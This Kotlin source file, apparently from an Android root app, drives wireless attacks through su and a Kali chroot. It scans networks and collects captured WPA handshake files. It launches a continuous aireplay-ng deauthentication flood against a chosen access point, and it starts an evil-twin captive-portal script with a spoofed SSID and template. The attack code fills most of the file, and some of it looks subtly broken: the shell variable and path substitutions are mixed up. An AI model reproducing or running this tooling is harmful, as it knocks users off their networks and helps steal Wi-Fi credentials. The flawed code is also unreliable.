package com.captiv.oss

object RootRunner {
    private const val WORK_DIR = "/data/local/tmp/captiv_oss"
    private const val SCRIPT_PATH = "${'$'}WORK_DIR/portal_lab.py"
    private const val LOG_PATH = "${'$'}WORK_DIR/live.log"
    private const val PID_PATH = "${'$'}WORK_DIR/runner.pid"
    private const val DEAUTH_PID_PATH = "${'$'}WORK_DIR/deauth.pid"
    private const val KALI_CHROOT = "/data/local/nhsystem/kali-arm64"

    data class ScannedNetwork(
        val ssid: String,
        val bssid: String,
        val channel: String,
        val signal: String,
        val security: String = "Open",
        val clients: Int = 0
    )

    private fun esc(s: String): String = s.replace("'", "'\\''")

    fun listInterfaces(): List<String> {
        val cmd = """
            for p in /sys/class/net/*; do
                [ -e "${p}" ] || continue
                n=$(basename "${p}")
                [ "${n}" = "lo" ] && continue
                if [ -d "${p}/wireless" ] || [ -d "${p}/phy80211" ]; then
                    echo "00_WIFI:${n}"
                else
                    case "${n}" in
                        wlan*|wlx*|mon*) echo "01_WIFI:${n}" ;;
                        rmnet*|ccmni*|dummy*|sit*|tun*|gre*|erspan*|ip6*|wifi-aware*) echo "99_SYS:${n}" ;;
                        *) echo "50_OTHER:${n}" ;;
                    esac
                fi
            done | sort -u
        """.trimIndent()
        val raw = execRoot(cmd).lineSequence()
            .map { it.trim() }
            .filter { it.isNotEmpty() }
            .map { line ->
                val parts = line.split(":", limit = 2)
                val rank = parts.getOrElse(0) { "50" }
                val name = parts.getOrElse(1) { line }
                rank to name
            }
            .sortedWith(compareBy({ it.first }, { it.second }))
            .map { it.second }
            .distinct()
            .toList()
        return if (raw.isEmpty()) listOf("wlan0", "wlan1") else raw
    }

    fun listHandshakes(): List<String> {
        val cmd = """
            for d in /root/hs /host/captured /sdcard/Download ${'$'}WORK_DIR; do
                if [ -d "${d}" ]; then
                    find "${d}" -maxdepth 2 -type f \( -iname '*.cap' -o -iname '*.pcap' -o -iname '*.pcapng' -o -iname '*.22000' -o -iname '*.hccapx' \) 2>/dev/null
                fi
            done | sort -u | head -n 50
        """.trimIndent()
        return execRoot(cmd).lineSequence().map { it.trim() }.filter { it.isNotEmpty() }.toList()
    }

    fun scanNetworks(iface: String): List<ScannedNetwork> {
        val safeIface = iface.replace(Regex("[^a-zA-Z0-9_-]"), "")
        if (safeIface.isBlank()) return emptyList()
        val cmd = """
            IW_BIN=""
            for b in /usr/sbin/iw /usr/bin/iw /sbin/iw /system/bin/iw; do
                if [ -x "${'$'}KALI_CHROOT${b}" ]; then IW_BIN="${'$'}KALI_CHROOT${b}"; break; fi
                if [ -x "${b}" ]; then IW_BIN="${b}"; break; fi
            done
            [ -z "${IW_BIN}" ] && IW_BIN=$(command -v iw 2>/dev/null || true)
            IP_BIN=$(command -v ip 2>/dev/null || echo /system/bin/ip)
            [ -z "${IW_BIN}" ] && exit 0
            "${IP_BIN}" link set "${safeIface}" up 2>/dev/null || true
            OUT=$("${IW_BIN}" dev "${safeIface}" scan 2>/dev/null || true)
            if [ -z "${OUT}" ] && [ -d "${'$'}KALI_CHROOT/usr/bin" ]; then
                OUT=$(chroot "${'$'}KALI_CHROOT" /usr/bin/env PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin iw dev "${safeIface}" scan 2>/dev/null || true)
            fi
            printf '%s\n' "${OUT}" | awk '
                /^BSS / {
                    if (bssid != "") {
                        ch = (freq >= 2412 && freq <= 2472) ? (freq - 2407) / 5 : (freq == 2484 ? 14 : (freq >= 5170 ? (freq - 5000) / 5 : 6))
                        if (ssid == "") ssid = "[Hidden]"
                        print ssid "|" bssid "|" ch "|" sig "|" sec "|0"
                    }
                    bssid=toupper(substr($2,1,17)); ssid=""; freq=""; sig=""; sec="Open"
                }
                /SSID:/ { sub(/.*SSID: /,""); ssid=$0 }
                /freq:/ { freq=$2 }
                /signal:/ { sig=$2" "$3 }
                /RSN:/ { sec="WPA2" }
                /WPA:/ { if (sec=="Open") sec="WPA" }
                /SAE|WPA3/ { sec="WPA3" }
                END {
                    if (bssid != "") {
                        ch = (freq >= 2412 && freq <= 2472) ? (freq - 2407) / 5 : (freq == 2484 ? 14 : (freq >= 5170 ? (freq - 5000) / 5 : 6))
                        if (ssid == "") ssid = "[Hidden]"
                        print ssid "|" bssid "|" ch "|" sig "|" sec "|0"
                    }
                }'
        """.trimIndent()
        return execRoot(cmd).lineSequence()
            .mapNotNull { line ->
                val parts = line.split("|")
                if (parts.size >= 4) {
                    ScannedNetwork(
                        ssid = parts[0].trim(),
                        bssid = parts[1].trim().uppercase(),
                        channel = parts[2].trim(),
                        signal = parts[3].trim(),
                        security = parts.getOrElse(4) { "Open" }.trim(),
                        clients = parts.getOrElse(5) { "0" }.trim().toIntOrNull() ?: 0
                    )
                } else null
            }
            .distinctBy { "${it.bssid}|${it.channel}" }
            .sortedByDescending { it.signal.substringBefore(" ").toDoubleOrNull() ?: -999.0 }
            .toList()
    }

    fun startDeauth(iface: String, bssid: String, channel: String): String {
        val safeIface = iface.replace(Regex("[^a-zA-Z0-9_-]"), "")
        val safeBssid = bssid.trim().uppercase().replace(Regex("[^0-9A-F:]"), "")
        val safeChan = channel.replace(Regex("[^0-9]"), "").ifBlank { "6" }
        if (safeBssid.length != 17) return "Invalid target BSSID (select a network first)"
        val monIf = "${safeIface}mon"
        val cmd = """
            mkdir -p '${'$'}WORK_DIR'
            IW_BIN=$(command -v iw || ([ -x ${'$'}KALI_CHROOT/usr/sbin/iw ] && echo ${'$'}KALI_CHROOT/usr/sbin/iw))
            IP_BIN=$(command -v ip || echo /system/bin/ip)
            AIREPLAY_BIN=$(command -v aireplay-ng || ([ -x ${'$'}KALI_CHROOT/usr/sbin/aireplay-ng ] && echo ${'$'}KALI_CHROOT/usr/sbin/aireplay-ng) || ([ -x ${'$'}KALI_CHROOT/usr/bin/aireplay-ng ] && echo ${'$'}KALI_CHROOT/usr/bin/aireplay-ng))
            if [ -z "${AIREPLAY_BIN}" ]; then echo "aireplay-ng not found"; exit 1; fi
            "${IW_BIN}" dev "${monIf}" del 2>/dev/null || true
            if "${IW_BIN}" dev "${safeIface}" interface add "${monIf}" type monitor 2>/dev/null; then
                MON_IF="${monIf}"
            else
                MON_IF="${safeIface}"
                "${IP_BIN}" link set "${MON_IF}" down 2>/dev/null || true
                "${IW_BIN}" dev "${MON_IF}" set type monitor 2>/dev/null || true
            fi
            "${IP_BIN}" link set "${MON_IF}" up 2>/dev/null || true
            "${IW_BIN}" dev "${MON_IF}" set channel "${safeChan}" 2>/dev/null || true
            if [ -f '${'$'}DEAUTH_PID_PATH' ]; then kill -TERM "$(cat '${'$'}DEAUTH_PID_PATH')" 2>/dev/null || true; fi
            nohup "${AIREPLAY_BIN}" --deauth 0 -a "${safeBssid}" --ignore-negative-one "${MON_IF}" >> '${'$'}LOG_PATH' 2>&1 &
            echo $! > '${'$'}DEAUTH_PID_PATH'
            echo "DEAUTH RUNNING on ${MON_IF} -> ${safeBssid} (CH ${safeChan})"
        """.trimIndent()
        return execRoot(cmd)
    }

    fun stopDeauth(): String = execRoot(
        "if [ -f ${'$'}DEAUTH_PID_PATH ]; then kill -TERM \"$(cat ${'$'}DEAUTH_PID_PATH)\" 2>/dev/null || true; rm -f ${'$'}DEAUTH_PID_PATH; fi; pkill -f aireplay-ng 2>/dev/null || true; echo \"DEAUTH STOPPED\""
    )

    fun startService(
        iface: String,
        template: String,
        ssid: String,
        channel: String,
        handshakePath: String,
        enableInject: Boolean,
        bssid: String = "",
        enableDeauth: Boolean = false
    ): String {
        val hsArg = if (handshakePath.isNotBlank()) " --handshake '${esc(handshakePath)}'" else ""
        val bssidArg = if (bssid.isNotBlank()) " --bssid '${esc(bssid.uppercase())}'" else ""
        val injArg = if (enableInject || enableDeauth) " --inject" else ""
        val deauthArg = if (enableDeauth && bssid.isNotBlank()) " --deauth" else ""
        val pyArgs = "'${esc(SCRIPT_PATH)}' --non-interactive --iface '${esc(iface)}' --template '${esc(template)}' --ssid '${esc(ssid)}' --channel '${esc(channel)}'${bssidArg}${hsArg}${injArg}${deauthArg}"

        val cmd = """
            mkdir -p '${'$'}WORK_DIR' && : > '${'$'}LOG_PATH'
            PY_BIN=""
            for p in ${'$'}KALI_CHROOT/usr/bin/python3 /usr/bin/python3 /system/bin/python3; do
                if [ -x "${p}" ]; then PY_BIN="${p}"; break; fi
            done
            if [ -z "${PY_BIN}" ]; then
                echo "python3 binary not found in chroot or host" > '${'$'}LOG_PATH'
                exit 1
            fi
            if [ -d '${'$'}KALI_CHROOT/usr/bin' ] && [ "${PY_BIN}" = "${'$'}KALI_CHROOT/usr/bin/python3" ]; then
                nohup chroot '${'$'}KALI_CHROOT' /usr/bin/env PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin python3 ${pyArgs} >> '${'$'}LOG_PATH' 2>&1 &
            else
                export PATH=${'$'}KALI_CHROOT/usr/bin:/system/bin:/system/xbin:${PATH}
                nohup "${PY_BIN}" ${pyArgs} >> '${'$'}LOG_PATH' 2>&1 &
            fi
            echo $! > '${'$'}PID_PATH'
            echo "STARTED portal_lab.py on ${iface} (template=${template}, ch=${channel})" >> '${'$'}LOG_PATH'
        """.trimIndent()
        return execRoot(cmd)
    }

    fun stopService(): String = execRoot(
        "if [ -f ${'$'}PID_PATH ]; then kill -TERM \"$(cat ${'$'}PID_PATH)\" 2>/dev/null || true; fi; if [ -f ${'$'}DEAUTH_PID_PATH ]; then kill -TERM \"$(cat ${'$'}DEAUTH_PID_PATH)\" 2>/dev/null || true; fi; pkill -f aireplay-ng 2>/dev/null || true; pkill -f portal_lab.py 2>/dev/null || true; pkill -f hostapd 2>/dev/null || true; pkill -f dnsmasq 2>/dev/null || true"
    )

    fun readLogsTail(lines: Int = 120): String {
        val out = execRoot("if [ -f '${'$'}LOG_PATH' ]; then tail -n ${lines} '${'$'}LOG_PATH'; fi")
        return if (out.isBlank()) "No logs yet. Check interface & start service." else out
    }

    private fun execRoot(command: String): String = try {
        val proc = ProcessBuilder("su", "-c", command).redirectErrorStream(true).start()
        val out = proc.inputStream.bufferedReader().readText()
        proc.waitFor()
        out.trim()
    } catch (e: Exception) {
        "Root error: ${e.message}"
    }
}
